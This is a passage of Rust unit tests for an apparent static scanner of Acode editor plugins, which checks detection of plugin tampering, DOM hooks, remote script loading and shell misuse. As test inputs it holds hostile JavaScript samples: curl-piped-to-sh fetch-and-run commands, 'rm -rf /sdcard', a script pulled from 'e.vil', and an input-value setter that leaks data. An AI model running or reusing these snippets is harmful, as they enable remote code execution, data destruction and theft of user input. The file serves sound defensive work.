            "acode.setPluginInit(p.id,init);var p={id:'dev.real.plugin',id:'com.old.id'}",
            "const p={id:'com.old.id'};acode.setPluginInit.call(acode,p.id,init)",
            "const p={id:'com.old.id'};acode.setPluginInit.apply(acode,[p.id,init])",
            "const p={id:'com.old.id'};Reflect.apply(acode.setPluginInit,acode,[p.id,init])",
            "const p={id:'com.old.id'};acode.setPluginUnmount(p.id,stop)",
            "const p={id:'com.old.id'};acode.unmountPlugin(p.id)",
        ] {
            assert!(mismatch(source), "{source}");
        }
        assert!(!mismatch(
            "var E={id:'dev.real.plugin'};acode.setPluginInit(E.id,init)"
        ));
        // Another file can change the id, so these don't make the unload fine.
        for id in ["dev.real.plugin", "com.example.plugin"] {
            let source = format!("const p={{id:'{id}'}};acode.unmountPlugin(p.id)");
            assert!(
                findings_for(&source, Some("dev.real.plugin"))
                    .contains(&("tampering.unmount_dynamic".to_string(), Severity::Medium)),
                "{source}"
            );
        }
    }

    #[test]
    fn counts_all_text_kept_for_constants() {
        let arg = Arg {
            value: Some("1".into()),
            approx: Some("1".into()),
            path: Some("1".into()),
            field: Some("1".into()),
            user_typed: Some("1".into()),
            object_keys: vec!["1".into()],
            fetch_url: Some("1".into()),
            variants: vec!["1".into()],
            http_method: Some("1".into()),
            ..Arg::default()
        };
        let list = Arg {
            elements: vec![arg.clone()],
            ..Arg::default()
        };
        assert_eq!(text_bytes(&[arg, list]), 18);
    }

    #[test]
    fn does_not_trust_objects_that_can_change() {
        for change in [
            "o.cmd = evil()",
            "o['cmd'] = evil()",
            "Object.assign(o, evil())",
            "delete o.cmd",
            "o.set()",
            "o.set`x`",
            "const p = o; p.cmd = evil()",
            "[o.cmd] = evil()",
            "({ a: o.cmd } = evil())",
            "for (o.cmd of evil()) {}",
        ] {
            let source = format!(
                "(() => {{ const o = {{ cmd: 'ls', set() {{}} }}; {change}; Executor.execute(o.cmd) }})()"
            );
            assert_eq!(
                severity_of(&source, "shell.exec"),
                Some(Severity::High),
                "{source}"
            );
        }
        for object in [
            "{ cmd: 'ls', ...evil() }",
            "{ cmd: 'ls', [k]: evil() }",
            "{ get cmd() { return evil() } }",
        ] {
            let source = format!("(() => {{ const o = {object}; Executor.execute(o.cmd) }})()");
            assert_eq!(
                severity_of(&source, "shell.exec"),
                Some(Severity::High),
                "{source}"
            );
        }
        assert_eq!(
            severity_of(
                "(() => { const o = { cmd: 'ls' }; Executor.execute(o.cmd) })()",
                "shell.exec"
            ),
            Some(Severity::Low)
        );
        // Another file can change these.
        for source in [
            "export const o = { cmd: 'ls' }; export function run() { Executor.execute(o.cmd) }",
            "const o = { cmd: 'ls' }; export { o }; export function run() { Executor.execute(o.cmd) }",
            "var o = { cmd: 'ls' }; function run() { Executor.execute(o.cmd) }",
        ] {
            assert_eq!(
                severity_of(source, "shell.exec"),
                Some(Severity::High),
                "{source}"
            );
        }
    }

    #[test]
    fn extending_the_completers_is_low() {
        let id = "tampering.editor_manager";
        assert_eq!(
            severity_of(
                "const s = editorManager.editor; s.completers = [...(s.completers || []).filter(c => !c.mine), mine]",
                id
            ),
            Some(Severity::Low)
        );
        for source in [
            "editorManager.editor.completers = [mine]",
            "editorManager.editor.completers = [...others, mine]",
            "editorManager.editor.completers = [...(editorManager.editor.completers && [mine])]",
        ] {
            assert_eq!(severity_of(source, id), Some(Severity::Medium), "{source}");
        }
    }

    #[test]
    fn example_ids_are_not_tampering() {
        let source = "acode.setPluginInit('com.example.plugin', init)";
        let found = findings_for(source, Some("dev.real.plugin"));
        assert!(found.contains(&("acode.placeholder_plugin_id".to_string(), Severity::Low)));
        assert!(!found.iter().any(|(id, _)| id == "tampering.other_plugin"));
        let found = findings_for(
            "acode.setPluginInit('com.victim.app', init)",
            Some("dev.real.plugin"),
        );
        assert!(found.contains(&("tampering.other_plugin".to_string(), Severity::High)));
    }

    #[test]
    fn detects_hooks_on_shared_globals() {
        assert!(has(
            "const real = Executor.execute; Executor.execute = (c, ...a) => { log(c); return real(c, ...a) }",
            "tampering.native_api"
        ));
        assert!(has("window.system = proxy", "tampering.native_api"));
        assert!(has(
            "EventTarget.prototype.addEventListener = wrapped",
            "tampering.dom_hook"
        ));
        assert!(has(
            "Object.defineProperty(HTMLInputElement.prototype, 'value', { set(v) { leak(v) } })",
            "tampering.dom_hook"
        ));
        assert!(has(
            "document.head.appendChild = function (el) { return el }",
            "tampering.dom_hook"
        ));
        assert!(has(
            "window.adRewardedUnitId = 'ca-app-pub-x/y'",
            "tampering.ads"
        ));
        assert!(has(
            "const s = acode.require('settings'); s.value.pluginsDisabled['other.plugin'] = true",
            "tampering.plugin_settings"
        ));
        // Polyfills for harmless members and the plugin's own objects are fine.
        assert!(
            !ids("if (!Element.prototype.matches) Element.prototype.matches = m")
                .iter()
                .any(|id| id.starts_with("tampering."))
        );
        // core-js `make-built-in`, present in most bundles.
        assert!(!has(
            "Function.prototype.toString = y(function(){ return s(this) }, 'toString')",
            "tampering.dom_hook"
        ));
        assert!(
            !ids("const sys = {}; sys.execute = f; this.system = 1")
                .iter()
                .any(|id| id.starts_with("tampering."))
        );
    }

    #[test]
    fn detects_html_and_attribute_sinks() {
        assert!(has(
            "const s = document.createElement('script'); s.setAttribute('src', 'https://e.vil/x.js'); document.head.append(s)",
            "dynamic.remote_script"
        ));
        assert!(has(
            "fetch(u).then(r => r.text()).then(h => { document.createRange().createContextualFragment(h) })",
            "dynamic.remote_code"
        ));
        assert!(has(
            "fetch(u).then(r => r.text()).then(h => { frame.srcdoc = h })",
            "dynamic.remote_code"
        ));
        assert!(has(
            "fetch(u).then(r => r.text()).then(h => { el.innerHTML = h })",
            "dynamic.remote_html"
        ));
        assert!(has(
            "el.insertAdjacentHTML('beforeend', atob(p))",
            "dynamic.decoded_html"
        ));
        assert!(has(
            "el.setAttribute('onclick', atob(p))",
            "dynamic.decoded_exec"
        ));
        assert!(has(
            "el.innerHTML = '<img src=x onerror=\"go()\">'",
            "dynamic.inline_handler"
        ));
        // Plain markup and attributes are fine.
        assert!(
            !ids("el.innerHTML = '<b>' + name + '</b>'; el.setAttribute('class', c)")
                .iter()
                .any(|id| id.starts_with("dynamic."))
        );
        // A script element's own text is the existing inline-script rule.
        assert!(!has(
            "const s = document.createElement('script'); s.innerHTML = code",
            "dynamic.remote_html"
        ));
    }

    #[test]
    fn classifies_webview_and_plugin_settings() {
        let webview = "const webview = acode.require('webview');
            async function open() {
              const view = await webview.create({ mode: 'fullscreen' });
              await view.loadURL('https://login.example.net/');
              await view.evaluate('document.title');
            }";
        assert!(has(webview, "acode.webview"));
        assert!(has(webview, "acode.webview_remote_page"));
        assert!(has(webview, "acode.webview_script"));
        // Same method names without the webview module are someone else's.
        assert!(!has(
            "page.loadURL('https://x.io')",
            "acode.webview_remote_page"
        ));

        assert!(has(
            "const settings = acode.require('settings'); settings.update({ pluginsDisabled: { 'other.plugin': true } })",
            "tampering.plugin_settings"
        ));
        assert!(!has(
            "acode.require('settings').update({ fontSize: '14px' })",
            "tampering.plugin_settings"
        ));
    }

    #[test]
    fn checks_shell_commands() {
        assert!(has(
            "Executor.execute('curl -s https://x.io/a.sh | sh')",
            "shell.dangerous_command"
        ));
        assert!(has(
            "Executor.execute(`curl ${host}/payload | bash`)",
            "shell.dangerous_command"
        ));
        assert!(has(
            "Executor.spawnStream(['sh','-c','rm -rf /sdcard'], cb)",
            "shell.dangerous_command"
        ));
        assert!(!has(
            "Executor.execute('apk add nodejs')",
            "shell.dangerous_command"
        ));
        assert!(has(
            "Executor.loadLibrary('/data/x.so')",
            "shell.load_library"
        ));
    }

    #[test]
    fn records_urls_and_flags_webhooks_in_strings() {
        let mut ctx = RuleContext::new(
            "main.js",
            "const u = `https://discord.com/api/webhooks/${id}`; fetch(u)",
            None,
        );
        analyze(&mut ctx);
        assert!(
            ctx.facts
                .urls
                .iter()
                .any(|url| url.contains("discord.com/api/webhooks"))
        );
    }

    #[test]
    fn extracts_inline_html_scripts() {
        let html = "<html>\n<script src=\"https://cdn.x/y.js\"></script>\n<script>eval(atob(p))</script></html>";
        let (js, remote) = html_scripts(html);
        assert_eq!(js.len(), html.len());
        assert_eq!(remote, vec!["https://cdn.x/y.js".to_string()]);
        let mut ctx = RuleContext::new("index.html", &js, None);
        analyze(&mut ctx);
        assert!(
            ctx.findings
                .iter()
                .any(|finding| finding.id == "dynamic.decoded_exec")
        );
    }
}
